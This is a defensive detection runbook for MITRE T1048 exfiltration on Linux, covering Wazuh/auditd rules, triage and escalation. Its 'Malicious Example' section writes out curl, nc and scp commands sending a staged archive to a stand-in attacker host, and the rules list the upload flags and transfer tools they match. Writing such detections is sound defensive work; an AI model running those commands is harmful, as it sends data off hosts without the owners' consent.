# RUNBOOK: T1048 — Exfiltration Over Alternative Protocol

**Rule IDs:** 101040 (base) / 101041 (data-movement tools) / 101042 (curl/wget upload)
**Level:** 7 (101041) / 8 (101042) | **Tactic:** Exfiltration
**Platform:** Linux | **Log Source:** auditd execve -> Wazuh (stock rule 80700)

**Confidence:** 🟡 Medium. These tools are legitimate, so the rule is scoped to a **logged-in user**
(`auid>=1000`) and, for `curl`/`wget`, to invocations that carry an actual **upload flag** — a plain
download never alerts. It catches the "push data off the host" step. Confidence rises sharply when it
follows an archive alert (T1560.001) from the same user/session: archive-then-exfil is the collection→
exfiltration chain. **Validated live 2026-12-18**: 101041 (scp) and 101042 (curl `-T`) fired; a plain `curl` download did not alert (FP control confirmed). Captured alert in `validation/alert_sample.json`.

---

## Alert Summary
A logged-in user ran a tool capable of moving data off the host over an alternative protocol — `scp`,
`sftp`, `rsync`, `nc`/`ncat` (101041), or `curl`/`wget` with a file-upload flag (101042). This is the
exfiltration step: staged data being sent to an attacker-controlled destination.

## What Triggered It
auditd logged an `execve` of a transfer tool tagged `tripwire_exfil`, by a real user (`auid>=1000`). Stock
rule 80700 decodes it; 101040 matches the key; 101041 fires for data-movement binaries; 101042 fires for
`curl`/`wget` only when the args include `-T`, `--upload-file`, `-F`, `--form`, or `--post-file`.

## Detection Architecture Notes
- The audit watch (`auditd/audit.rules`, key `tripwire_exfil`) ties `execve` of each tool to the key with
  `-F auid>=1000 -F auid!=-1`, so system/daemon transfers do not alert.
- The execve args are decoded into `audit.execve.a0..aN`; 101042 also runs a `pcre2` regex over the event
  text to require an upload flag, which keeps routine `curl`/`wget` downloads quiet.
- Detection fires on the **command execution**, not on a successful connection — a blocked or failed
  transfer still alerts, which is what you want for a defense-in-depth signal.
- `-d`/`--data` are deliberately excluded from 101042: they are common in benign API calls. File-upload
  flags are the higher-signal indicators; a `--data @file` exfil variant is a roadmap enhancement.

## False Positive Scenarios
- An admin copying files with `scp`/`rsync` for legitimate backup or deployment. Expected — check the
  destination host and the files.
- `nc`/`ncat` used for a legitimate connectivity test (rare interactively).
- `curl -T` / `-F` uploading to a known internal service (artifact repo, CI). Confirm the destination.

## Triage Steps
1. Read `audit.command` (tool) and `audit.auid` (user) from the alert.
2. Read the full command from `audit.execve.a0..aN` (or shell history): what file is being sent, and to
   **which destination host/URL**? An external or unfamiliar destination is high priority.
3. Correlate with a preceding archive alert (T1560.001) or discovery/collection activity from the same
   session (`ses`/`ppid`): archive-then-exfil confirms the intent.
4. Check the destination against threat intel and egress policy; was the connection allowed by the
   firewall?
5. If data left the host, scope what was in the staged file/archive and treat it as exposed.

## Malicious Example
Exfiltrating a staged archive over HTTP upload or raw TCP:

    curl -T /tmp/loot.tgz https://attacker.example/up     (101042)
    nc attacker.example 443 < /tmp/loot.tgz               (101041)
    scp /tmp/loot.tgz user@attacker.example:/drop/        (101041)

## Escalation Criteria
Escalate immediately if:
- The destination is external or unrecognized.
- The transfer follows an archive (T1560.001) or collection of sensitive data.
- The file being sent is an archive, a credential store, a database dump, or config.
